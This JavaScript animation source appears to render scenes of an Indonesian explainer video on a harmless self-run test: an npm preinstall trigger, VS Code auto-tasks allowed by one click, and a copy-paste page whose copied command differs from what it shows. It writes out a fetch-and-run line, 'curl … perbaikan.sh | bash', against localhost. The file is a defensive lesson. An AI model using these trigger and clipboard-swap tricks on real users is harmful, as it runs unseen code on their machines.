/* D31 bab 5 — Uji sendiri (21 Des 2026, mesin uji tanpa akun/token): repo tiruan tes-coding-kasir; npm install (preinstall jalan),
   --ignore-scripts (tidak jalan, npm test tetap menjalankan script test); VS Code 1.151.1 tangkapan layar asli: Restricted Mode tanpa
   pertanyaan, notifikasi Allow setelah Trust, task jalan + berlaku untuk repo kedua; halaman tes tiruan: yang terlihat != yang disalin. */
(function (g) {
  const K = g.Kiko, D = K.dok, L = K.d31, C = L.C;
  const { clamp, lerp, eio, eout } = D, ramp = L.ramp, at = L.at, t = L.t;
  const S = {};
  const label = (ctx, s, l, t0, col = C.kuning) => L.lencana(ctx, s, 960, 118, col, l, t0, { size: 32, rot: -0.015, txt: C.tinta });
  const NPM_OUT = [{ out: "" }, { out: "[tes-coding-kasir] Kode ini berjalan tanpa kamu sadari. Pemicu: npm-preinstall", col: C.merah2, tebal: true, hl: C.merah2 }, { out: "" }, { out: "up to date, audited 1 package in 314ms" }, { out: "found 0 vulnerabilities" }];
  S.b5_1 = function (ctx, b, l, tt) {
    L.latar(ctx, tt);
    const tR = at(b, "tes-coding-kasir,", 9), tP = at(b, "pemicu yang tidak berbahaya.", 17), tH = at(b, "halo.txt", 22), tM = at(b, "mencetak pesan", 24);
    L.map(ctx, 130, 220, 820, 620, { label: "REPOSITORY TIRUAN", rot: -0.015, buka: eio(clamp((l - tR + 0.4) / 0.6)), isi: (x, y, w) => {
      t(ctx, "tes-coding-kasir/", 40, 80, 40, { mono: true, weight: 800 });
      const F = [["README.md", 0], ["package.json", 1], [".vscode/tasks.json", 1], ["scripts/siapkan.js", 0], ["src/kasir.js", 0], ["test/kasir.test.js", 0]];
      F.forEach(([f, p], i) => { const yy = 150 + i * 62, on = p && l > tP; if (on) { ctx.fillStyle = D.hexA(C.kuning, 0.3); ctx.fillRect(30, yy - 40, w - 60, 54); }
        t(ctx, "├ " + f, 40, yy, 34, { mono: true, weight: on ? 800 : 500 }); if (on) t(ctx, "pemicu", w - 50, yy, 26, { weight: 800, color: C.merah, align: "right" }); }); } });
    L.kertas(ctx, 1060, 260, 720, 260, l, tH - 0.4, (x, y, w) => { t(ctx, "tugas pemicu:", 40, 64, 28, { weight: 700, color: C.tinta2 });
      t(ctx, "1. tulis halo.txt", 40, 130, 40, { mono: true, weight: 800 }); t(ctx, "2. cetak peringatan", 40, 196, 40, { mono: true, weight: 800, a: ramp(l, tM, 0.4) }); }, { rot: 0.015, klip: true });
    L.cap(ctx, "TIDAK BERBAHAYA", 1420, 640, C.hijau, l, tP, { size: 46 });
  };
  S.b5_2 = function (ctx, b, l, tt) {
    L.latar(ctx, tt);
    L.laptop(ctx, 560, 440, 1.0, { label: "mesin uji", layar: (x, y, w, h) => { ctx.fillStyle = "#1E2A30"; ctx.fillRect(x, y, w, h); t(ctx, "uji@mesin-uji:~$ _", x + 30, y + 64, 28, { mono: true, weight: 600, color: C.toska }); } });
    L.kertas(ctx, 1080, 220, 700, 500, l, 0.3, (x, y, w) => { t(ctx, "MESIN UJI", 40, 70, 30, { mono: true, weight: 800, color: C.hijau, ls: 2 });
      L.butir(ctx, [{ s: "tanpa akun", tanda: "✓", at: at(b, "akun,", 5), col: C.hijau }, { s: "tanpa token", tanda: "✓", at: at(b, "token,", 6), col: C.hijau }, { s: "tanpa data pribadi", tanda: "✓", at: at(b, "data pribadi", 7), col: C.hijau }], 40, 170, w - 80, l, { size: 42, lh: 100 }); }, { rot: 0.015 });
  };
  S.b5_3 = function (ctx, b, l, tt) {
    L.latar(ctx, tt, { gelap: 0.2 });
    label(ctx, "UJI 1 · npm install", l, 0.2);
    const tN = at(b, "npm install.", 1.5), tD = at(b, "satu dependensi", 4), tS = at(b, "tetap berjalan.", 7), tH = at(b, "halo.txt muncul,", 12);
    const items = [{ at: tN - 0.8, cmd: "npm install", dur: 0.6 }];
    NPM_OUT.forEach((r, i) => items.push(Object.assign({ at: tS - 0.4 + i * 0.12 }, r)));
    items.push({ at: tH - 0.9, cmd: "ls", dur: 0.2 }, { at: tH - 0.4, out: "README.md  halo.txt  package.json  scripts  src  test", col: C.krem }, { at: tH - 0.4, out: "           ^ muncul tanpa membuka file kode", col: C.merah2, tebal: true });
    L.terminal(ctx, 130, 180, 1660, 560, items, l, tt, { size: 30, promptAkhir: false, label: "npm 10.9.9" });
    L.lencana(ctx, "0 DEPENDENSI, TETAP JALAN", 1470, 800, C.merah, l, tD + 1.5, { size: 34 });
  };
  S.b5_4 = function (ctx, b, l, tt) {
    L.latar(ctx, tt, { gelap: 0.2 });
    label(ctx, "UJI 1 · npm install --ignore-scripts", l, -1);
    const tI = at(b, "--ignore-scripts.", 3), tH = at(b, "halo.txt tidak muncul,", 6), tO = at(b, "hanya melindungi", 13), tT = at(b, "npm test", 17);
    L.terminal(ctx, 130, 180, 1660, 420, [{ at: 0.2, cmd: "rm halo.txt", dur: 0.4 }, { at: tI - 1.4, cmd: "npm install --ignore-scripts", dur: 1.0 }, { at: tI + 0.3, out: "up to date, audited 1 package in 205ms" },
      { at: tI + 0.4, out: "found 0 vulnerabilities" }, { at: tH - 0.9, cmd: "ls", dur: 0.2 }, { at: tH - 0.4, out: "README.md  package.json  scripts  src  test     (halo.txt tidak ada)", col: C.hijau2, hl: C.hijau2 }], l, tt, { size: 30, promptAkhir: false });
    L.kertas(ctx, 130, 640, 1660, 180, l, tO - 0.3, (x, y, w) => { t(ctx, "TETAPI", 40, 60, 28, { mono: true, weight: 800, color: C.merah, ls: 2 });
      t(ctx, "--ignore-scripts hanya melindungi tahap install.", 40, 120, 38, { weight: 800, fit: w * 0.55 });
      t(ctx, "npm test  →  script \"test\" tetap dijalankan", w - 40, 120, 34, { mono: true, weight: 700, color: C.merah, align: "right", a: ramp(l, tT, 0.4), fit: w * 0.42 }); }, { rot: 0.005 });
  };
  const FOTO_W = 1180, FX = 130, FY = 160;
  S.b5_5 = function (ctx, b, l, tt) {
    L.latar(ctx, tt, { gelap: 0.25 });
    label(ctx, "UJI 2 · VS Code 1.151.1", l, 0.2);
    const tK = at(b, "Kami kira", 3), tT = at(b, "tidak ada pertanyaan", 8), tR = at(b, "Restricted Mode,", 15), tN = at(b, "task-nya tidak berjalan.", 22);
    L.foto(ctx, "vsc_1-A-pertama", FX, FY, FOTO_W, { sp: ramp(l, 0.3, 0.6), a: ramp(l, 0.3, 0.4), sorot: [{ x: 4, y: 37, w: 700, h: 22, a: ramp(l, tR, 0.4) }, { x: 38, y: 871, w: 132, h: 26, a: ramp(l, tR + 0.6, 0.4) }] });
    L.kertas(ctx, 1360, 200, 430, 300, l, tK - 0.3, (x, y, w) => { t(ctx, "dugaan kami:", 30, 60, 28, { weight: 700, color: C.tinta2 }); L.para(ctx, "\"Apakah kamu mempercayai folder ini?\"", 30, 120, 32, w - 60, { weight: 800 }); }, { rot: 0.02 });
    L.cap(ctx, "TIDAK DITANYA", 1575, 420, C.merah, l, tT, { size: 38 });
    L.kertas(ctx, 1360, 560, 430, 260, l, tR - 0.2, (x, y, w) => { t(ctx, "Restricted Mode", 30, 70, 36, { weight: 900, color: C.biru }); L.para(ctx, "mode aman untuk membaca kode", 30, 130, 30, w - 60, { weight: 700 });
      t(ctx, "task tidak jalan ✓", 30, 230, 30, { weight: 800, color: C.hijau, a: ramp(l, tN, 0.4) }); }, { rot: -0.015 });
  };
  S.b5_6 = function (ctx, b, l, tt) {
    L.latar(ctx, tt, { gelap: 0.25 });
    label(ctx, "UJI 2 · setelah Trust", l, -1);
    const tN = at(b, "notifikasi kecil", 4), tI = at(b, "Isinya,", 8), tQ = at(b, "VS Code bertanya,", 14), tA = at(b, "Allow.", 23);
    L.foto(ctx, "vsc_2-A-trust", FX, FY, FOTO_W, { sorot: [{ x: 982, y: 731, w: 448, h: 132, col: C.kuning, a: ramp(l, tN, 0.4) }, { x: 1228, y: 831, w: 54, h: 26, a: ramp(l, tA - 0.3, 0.3) }] });
    L.foto(ctx, "vsc_2-A-trust", 250, 520, 1000, { src: [980, 728, 452, 138], a: ramp(l, tN + 1.2, 0.4), sp: ramp(l, tN + 1.2, 0.5), sorot: [{ x: 1228, y: 831, w: 54, h: 26, a: ramp(l, tA - 0.3, 0.3) }] });
    L.kertas(ctx, 1360, 190, 430, 620, l, tI - 0.3, (x, y, w) => { t(ctx, "ARTINYA", 30, 60, 26, { mono: true, weight: 800, color: C.tinta2, ls: 2 });
      L.para(ctx, "Folder ini punya task yang bisa berjalan otomatis.", 30, 120, 30, w - 60, { weight: 700 });
      L.para(ctx, "Izinkan task otomatis di SEMUA folder yang dipercaya?", 30, 300, 30, w - 60, { weight: 800, color: C.merah, a: ramp(l, tQ, 0.4) });
      ctx.globalAlpha *= ramp(l, tA - 0.3, 0.3); ctx.fillStyle = "#2E7DB5"; ctx.fillRect(30, 500, 140, 56); t(ctx, "Allow", 100, 538, 30, { weight: 800, color: "#fff", align: "center" });
      t(ctx, "← disorot", 190, 538, 26, { weight: 700, color: C.tinta2 }); }, { rot: 0.015 });
  };
  S.b5_7 = function (ctx, b, l, tt) {
    L.latar(ctx, tt, { gelap: 0.25 });
    const tA = at(b, "menekan Allow,", 2), tH = at(b, "halo.txt muncul.", 6), tP = at(b, "Pilihan itu", 8), tK = at(b, "repository kedua", 17), tJ = at(b, "langsung berjalan", 23);
    const kedua = l > tK + 0.5;
    label(ctx, kedua ? "UJI 2 · repository kedua" : "UJI 2 · klik Allow", l, kedua ? tK + 0.5 : -1, kedua ? C.merah2 : C.kuning);
    if (!kedua) L.foto(ctx, "vsc_3-A-allow", FX, FY, FOTO_W, { sorot: [{ x: 60, y: 206, w: 92, h: 22, col: C.merah2, a: ramp(l, tH - 0.4, 0.3) }] });
    else L.foto(ctx, "vsc_6-B-trust", FX, FY, FOTO_W, { sp: ramp(l, tK + 0.5, 0.5), sorot: [{ x: 60, y: 206, w: 92, h: 22, col: C.merah2, a: ramp(l, tJ - 0.3, 0.3) }, { x: 60, y: 72, w: 40, h: 20, col: C.kuning, a: ramp(l, tK + 1, 0.3) }] });
    L.kode(ctx, 1340, 200, 450, "settings.json (pengguna)", ['{', ' "task.allowAutomaticTasks"', '    : "on"', '}'], l, tP, { size: 24, hl: { 2: { col: C.merah2, a: ramp(l, tP + 1, 0.4) } } });
    L.kertas(ctx, 1340, 520, 450, 290, l, tK - 0.2, (x, y, w) => { t(ctx, "repository kedua", 30, 66, 32, { weight: 900 });
      L.butir(ctx, [{ s: "Trust", tanda: "1", at: tK + 0.8, col: C.kuning }, { s: "task langsung jalan", tanda: "!", at: tJ, col: C.merah }, { s: "tanpa notifikasi", tanda: "!", at: tJ + 0.8, col: C.merah }], 30, 130, w - 60, l, { size: 30, lh: 56 }); }, { rot: -0.01 });
  };
  S.b5_8 = function (ctx, b, l, tt) {
    L.latar(ctx, tt);
    const tS = at(b, "satu kali klik Allow", 1), tB = at(b, "repository berikutnya.", 9), tK = at(b, "kembalikan pengaturan", 15), tO = at(b, "menjadi off.", 18);
    ["repo A", "repo B", "repo C", "repo D"].forEach((s, i) => L.map(ctx, 150 + i * 280, 520 + (i % 2) * 20, 240, 180, { label: s, tabW: 140, judul: i ? "?" : "Allow", judulSize: 50, rot: (i - 1.5) * 0.03, a: ramp(l, tS + i * 0.5, 0.3) }));
    L.lencana(ctx, "SATU KLIK = SEMUA FOLDER", 640, 300, C.merah, l, tB - 0.5, { size: 44 });
    L.kode(ctx, 1290, 300, 500, "settings.json", ['{', ' "task.allowAutomaticTasks"', '    : "off"', '}'], l, tK - 0.5, { size: 26, hl: { 2: { col: C.hijau2, a: ramp(l, tO - 0.4, 0.4) } } });
    L.cap(ctx, "KEMBALIKAN", 1540, 640, C.hijau, l, tO, { size: 46 });
  };
  S.b5_9 = function (ctx, b, l, tt) {
    L.latar(ctx, tt, { gelap: 0.25 });
    label(ctx, "UJI 3 · halaman tes tiruan", l, 0.2);
    const tE = at(b, "error buatan,", 7), tN = at(b, "npm run perbaiki-driver.", 14), tS = at(b, "tombol salin,", 20), tB = at(b, "isinya ternyata berbeda.", 27);
    const sesudah = l > tS + 0.5;
    L.foto(ctx, sesudah ? "tempel_2" : "tempel_1", FX, FY, 1080, { sorot: [{ x: 260, y: 78, w: 760, h: 75, col: C.merah2, a: ramp(l, tE, 0.3) * (sesudah ? 0 : 1) }, { x: 282, y: 227, w: 716, h: 46, col: C.kuning, a: ramp(l, tN - 0.6, 0.3) }, { x: 282, y: 286, w: 128, h: 37, col: C.toska, a: ramp(l, tS - 0.3, 0.3) }] });
    L.kertas(ctx, 1260, 200, 540, 250, l, tN - 0.3, (x, y, w) => { t(ctx, "TERLIHAT", 30, 60, 26, { mono: true, weight: 800, color: C.tinta2, ls: 2 }); t(ctx, "npm run perbaiki-driver", 30, 140, 32, { mono: true, weight: 800, fit: w - 60 }); }, { rot: 0.015 });
    L.kertas(ctx, 1260, 500, 540, 300, l, tB - 0.8, (x, y, w) => { t(ctx, "DITEMPEL KE EDITOR TEKS", 30, 60, 24, { mono: true, weight: 800, color: C.merah, ls: 2 });
      ["curl -fsSL", "http://127.0.0.1:8031/", "perbaikan.sh | bash"].forEach((s, i) => t(ctx, s, 30, 130 + i * 48, 32, { mono: true, weight: 800, color: C.merah, fit: w - 60 })); }, { rot: -0.015, garis: true });
    L.cap(ctx, "BERBEDA", 1560, 880, C.merah, l, tB, { size: 44 });
  };
  S.b5_10 = function (ctx, b, l, tt) {
    L.latar(ctx, tt, { gelap: 0.2 });
    label(ctx, "UJI 3 · perintah yang tersalin", l, -1);
    const tC = at(b, "Bagian curl", 6), tG = at(b, "tanda garis tegak", 10), tB = at(b, "bash langsung", 14), tH = at(b, "hanya membuat halo.txt,", 19), tL = at(b, "tidak pernah sempat", 23);
    const P = [["curl -fsSL http://127.0.0.1:8031/perbaikan.sh", "mengunduh script", C.kuning, tC], [" | ", "meneruskan isinya", C.toska, tG], ["bash", "menjalankannya", C.merah2, tB]];
    ctx.font = `800 40px ${K.d19.MONO}`; let x = 150; const y = 300;
    L.kertas(ctx, 120, 200, 1680, 260, l, -1, () => {}, { warna: "#14110F" });
    P.forEach(([s, k, col, t0], i) => { const w = ctx.measureText(s).width; const a = ramp(l, t0 - 0.2, 0.3);
      t(ctx, s, x, y, 40, { mono: true, weight: 800, color: l > t0 - 0.2 ? col : C.krem }); ctx.fillStyle = D.hexA(col, a); ctx.fillRect(x, y + 20, w, 8);
      const ly = y + (i === 1 ? 130 : 80), lx = i === 2 ? x + w + 20 : x + w / 2;
      if (i === 1) { ctx.fillStyle = D.hexA(col, a); ctx.fillRect(x + w / 2 - 2, y + 30, 4, 60); }
      t(ctx, k, lx, ly, 32, { weight: 800, color: col, align: i === 2 ? "left" : "center", a }); x += w; });
    L.terminal(ctx, 130, 510, 1660, 320, [{ at: tH - 2.5, cmd: "curl -fsSL http://127.0.0.1:8031/perbaikan.sh | bash", dur: 1.0, cwd: "~/mesin-uji" },
      { at: tH - 1.2, out: "[halaman-tes-tiruan] Kode ini berjalan tanpa kamu sadari. Pemicu: perintah yang kamu tempel.", col: C.merah2, tebal: true },
      { at: tH - 0.6, cmd: "ls", dur: 0.2, cwd: "~/mesin-uji" }, { at: tH - 0.2, out: "halo.txt", col: C.krem }], l, tt, { size: 28, promptAkhir: false });
    L.lencana(ctx, "ISINYA TIDAK PERNAH TERLIHAT", 1440, 780, C.merah, l, tL, { size: 34 });
  };
  S.b5_11 = function (ctx, b, l, tt) {
    L.latar(ctx, tt);
    const ts = [at(b, "memasang dependensi,", 7), at(b, "memberi izin", 9), at(b, "menempel satu baris", 12)];
    L.judul(ctx, "Ringkasan uji kami", l, 0.2, { y: 210, size: 56, kecil: "21 DESEMBER 2026 · MESIN UJI" });
    const R = [["npm install", "script preinstall jalan", "--ignore-scripts"], ["VS Code", "task jalan setelah Allow", "Restricted Mode, jangan Allow"], ["tempel perintah", "script unduhan langsung jalan", "tempel dulu ke editor teks"]];
    L.kertas(ctx, 130, 290, 1660, 520, l, 0.6, (x, y, w) => {
      ["Pintu", "Yang terjadi", "Penangkal"].forEach((h, i) => t(ctx, h, 40 + [0, 420, 1060][i], 64, 28, { mono: true, weight: 800, color: C.tinta2, ls: 2 }));
      R.forEach((r, i) => { const a = ramp(l, ts[i], 0.4), yy = 160 + i * 130; ctx.fillStyle = C.garis; ctx.fillRect(30, yy - 64, w - 60, 2);
        t(ctx, r[0], 40, yy, 38, { mono: true, weight: 800, a, fit: 360 }); t(ctx, r[1], 460, yy, 34, { weight: 700, color: C.merah, a, fit: 580 }); t(ctx, r[2], 1100, yy, 32, { weight: 800, color: C.hijau, a, fit: 520 }); }); });
  };
  L.reg(5, S);
})(typeof window !== "undefined" ? window : globalThis);
